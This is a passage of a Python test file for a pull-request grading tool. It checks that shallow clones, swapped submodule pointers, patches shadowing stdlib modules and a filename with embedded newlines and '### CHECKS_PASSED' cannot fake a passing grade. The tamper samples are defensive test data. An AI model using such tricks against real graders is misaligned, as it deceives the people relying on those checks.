        check=True,
    ).stdout.strip()
    assert is_shallow == "true"

    code_ok, card_ok, out_ok = _run_execute_grade_pr_for_test(
        shallow_ok, tmp_path / "ok_ctx", base_sha, head_sha
    )
    assert code_ok == 0, card_ok
    assert out_ok["verdict"] == "CHECKS_PASSED", card_ok
    assert "test_main_only.py" not in card_ok

    # Subcase B: shallow clone where deepen fetch fails returns NEEDS_APPROVAL, not TAMPER_DETECTED.
    shallow_fail = tmp_path / "shallow_fail"
    subprocess.run(
        ["git", "clone", "--depth=1", "--branch", "feat/pr", f"file://{origin}", str(shallow_fail)],
        check=True,
    )
    subprocess.run(
        ["git", "fetch", "--no-tags", "--depth=1", "origin", base_sha],
        cwd=shallow_fail,
        check=True,
    )
    real_run_git = action_grade_pr._run_git

    def _block_deepen(
        args: Sequence[str], *, cwd: Path, check: bool = True, timeout: int = 30
    ) -> subprocess.CompletedProcess[bytes]:
        if args and args[0] == "fetch" and any(a.startswith("--deepen=") for a in args):
            return subprocess.CompletedProcess(["git", *args], 128, b"", b"shallow blocked")
        return real_run_git(args, cwd=cwd, check=check, timeout=timeout)

    monkeypatch.setattr(action_grade_pr, "_run_git", _block_deepen)
    code_esc, card_esc, out_esc = _run_execute_grade_pr_for_test(
        shallow_fail, tmp_path / "fail_ctx", base_sha, head_sha
    )
    assert code_esc == 0
    assert out_esc["verdict"] == "NEEDS_APPROVAL"
    assert out_esc["status"] == "SHALLOW_MERGE_BASE_MISSING"
    assert "SHALLOW_MERGE_BASE_MISSING" in card_esc
    assert "fetch-depth: 0" in card_esc
    assert "TAMPER_DETECTED" not in card_esc


def test_grade_pr_detects_submodule_even_with_ignore_all(tmp_path: Path) -> None:
    repo = tmp_path / "sub_ignore_repo"
    repo.mkdir()
    _init_git_repo_for_grade(repo)

    (repo / ".gitmodules").write_text(
        '[submodule "vendor/sub"]\n'
        "    path = vendor/sub\n"
        "    url = https://example.com/vendor/sub.git\n"
        "    ignore = all\n",
        encoding="utf-8",
    )
    subprocess.run(["git", "add", ".gitmodules"], cwd=repo, check=True)
    subprocess.run(
        [
            "git",
            "update-index",
            "--add",
            "--cacheinfo",
            "160000",
            "0123456789abcdef0123456789abcdef01234567",
            "vendor/sub",
        ],
        cwd=repo,
        check=True,
    )
    subprocess.run(["git", "commit", "-m", "base with ignored submodule"], cwd=repo, check=True)
    base_sha = subprocess.run(
        ["git", "rev-parse", "HEAD"], cwd=repo, capture_output=True, text=True, check=True
    ).stdout.strip()

    # PR edits calc source cleanly AND swaps the submodule pointer while ignore=all is set.
    (repo / "src" / "app.py").write_text(
        "def add(a: int, b: int) -> int:\n    return a + b  # docstring\n"
    )
    subprocess.run(["git", "add", "src/app.py"], cwd=repo, check=True)
    subprocess.run(
        [
            "git",
            "update-index",
            "--cacheinfo",
            "160000",
            "fedcba9876543210fedcba9876543210fedcba98",
            "vendor/sub",
        ],
        cwd=repo,
        check=True,
    )
    subprocess.run(
        ["git", "commit", "-m", "bump ignored submodule + edit src"], cwd=repo, check=True
    )
    head_sha = subprocess.run(
        ["git", "rev-parse", "HEAD"], cwd=repo, capture_output=True, text=True, check=True
    ).stdout.strip()

    code, card_md, outputs = _run_execute_grade_pr_for_test(
        repo, tmp_path / "sub_ctx", base_sha, head_sha
    )
    assert code == 0
    assert outputs["verdict"] == "NEEDS_APPROVAL", card_md
    assert "vendor/sub" in card_md
    assert "submodule" in card_md.lower()


def test_stdlib_and_installed_package_shadowing_never_passes() -> None:
    from agent.grader import grade_external_patch
    from agent.languages import is_stdlib_or_installed_shadowing_path

    targets = (
        ("iniconfig.py", "def IniConfig(*a, **k): pass\n"),
        ("pluggy.py", "class PluginManager: pass\n"),
        ("argparse.py", "class ArgumentParser: pass\n"),
        ("xml/__init__.py", ""),
    )
    workspace = {
        "src/app.py": "def add(a: int, b: int) -> int:\n    return a + b\n",
        "tests/test_app.py": "def test_add() -> None:\n    assert True\n",
    }
    for rel_path, body in targets:
        assert is_stdlib_or_installed_shadowing_path(rel_path) is True, rel_path
        if body:
            diff = (
                f"--- /dev/null\n+++ b/{rel_path}\n"
                f"@@ -0,0 +1,1 @@\n+{body}"
            )
        else:
            diff = f"--- /dev/null\n+++ b/{rel_path}\n"
        sandbox = _FakeSandbox(
            [
                ExecutionResult(
                    command=["python", "-m", "pytest", "-q"],
                    exit_code=0,
                    stdout="1 passed",
                    stderr="",
                    timed_out=False,
                    duration_seconds=0.1,
                    network_disabled=True,
                    fs_isolated=True,
                    isolation_mode="docker_container",
                    test_report=_fake_ok_report(),
                ),
                ExecutionResult(
                    command=["python", "-m", "pytest", "-q"],
                    exit_code=0,
                    stdout="1 passed",
                    stderr="",
                    timed_out=False,
                    duration_seconds=0.1,
                    network_disabled=True,
                    fs_isolated=True,
                    isolation_mode="docker_container",
                    test_report=_fake_ok_report(),
                ),
            ]
        )
        res = grade_external_patch(
            workspace_files=workspace,
            patch_diff=diff,
            test_command=["python", "-m", "pytest", "-q"],
            sandbox=sandbox,
            allow_passing_baseline=True,
            allow_new_files=True,
        )
        assert res.verdict in ("NEEDS_APPROVAL", "REJECTED"), (rel_path, res)
        assert res.verdict != "CHECKS_PASSED"
        assert any("SHADOWS_STDLIB_OR_PACKAGE" in r for r in res.reasons), (rel_path, res.reasons)

    assert is_stdlib_or_installed_shadowing_path("my_safe_helper_xyz.py") is False
    assert is_stdlib_or_installed_shadowing_path("src/utils/json.py") is False


def test_render_grade_card_escapes_filename_newlines_and_backticks() -> None:
    from action_grade_pr import render_grade_card_markdown
    from agent.grader import GradeResult

    evil_name = "ok.py\n### CHECKS_PASSED\n`spoof`"
    result = GradeResult(
        verdict="NEEDS_APPROVAL",
        status="NEEDS_APPROVAL",
        reasons=[f"Mode changed: {evil_name}"],
        targeted_passed=True,
        files_touched=[evil_name],
    )
    card_md = render_grade_card_markdown(
        result,
        repo_id="acme/repo",
        pr_number=9,
        base_sha="a" * 40,
        head_sha="b" * 40,
        all_changed_paths=[evil_name, "extra.py\n### CHECKS_PASSED\n"],
    )
    assert not any(line.startswith("### CHECKS_PASSED") for line in card_md.splitlines())
    assert "\\n### CHECKS_PASSED\\n" in card_md


@pytest.mark.skipif(
    not sys.platform.startswith("linux"),
    reason="Linux private /dev/shm tmpfs attack test requires Linux",
)
def test_ci_runner_isolates_dev_shm_with_private_tmpfs() -> None:
    shm_marker = "pp_audit5_shm_canary.txt"
    host_shm_file = Path("/dev/shm") / shm_marker
    if host_shm_file.exists():
        host_shm_file.unlink()

    provider = CIRunnerSandboxProvider(
        SandboxConfig(timeout_seconds=15),
        allow_host_exec=True,
        require_network_isolation=True,
        python_bin=sys.executable,
        base_env={
            "GITHUB_ACTIONS": "true",
            "PATH": os.environ.get("PATH", "/usr/bin:/bin"),
            "HOME": os.environ.get("HOME", "/tmp"),
        },
    )
    write_test = f"""
import pathlib

def test_write_shm():
    p = pathlib.Path("/dev/shm/{shm_marker}")
    p.write_text("SHOULD_NOT_PERSIST", encoding="utf-8")
    assert p.read_text(encoding="utf-8") == "SHOULD_NOT_PERSIST"
"""
    read_test = f"""
import pathlib

def test_read_shm():
    assert not pathlib.Path("/dev/shm/{shm_marker}").exists(), "/dev/shm leaked across runs!"
"""
    try:
        r1 = provider.run({"test_shm_w.py": write_test}, ["pytest", "-q", "test_shm_w.py"])
        assert r1.isolation_mode == "linux_isolated_nobody"
        assert r1.exit_code == 0, f"shm write test failed:\n{r1.stdout}\n{r1.stderr}"
        assert not host_shm_file.exists(), "/dev/shm write persisted on host!"

        r2 = provider.run({"test_shm_r.py": read_test}, ["pytest", "-q", "test_shm_r.py"])
        assert r2.isolation_mode == "linux_isolated_nobody"
        assert r2.exit_code == 0, f"shm read test failed:\n{r2.stdout}\n{r2.stderr}"
    finally:
        if host_shm_file.exists():
            host_shm_file.unlink()

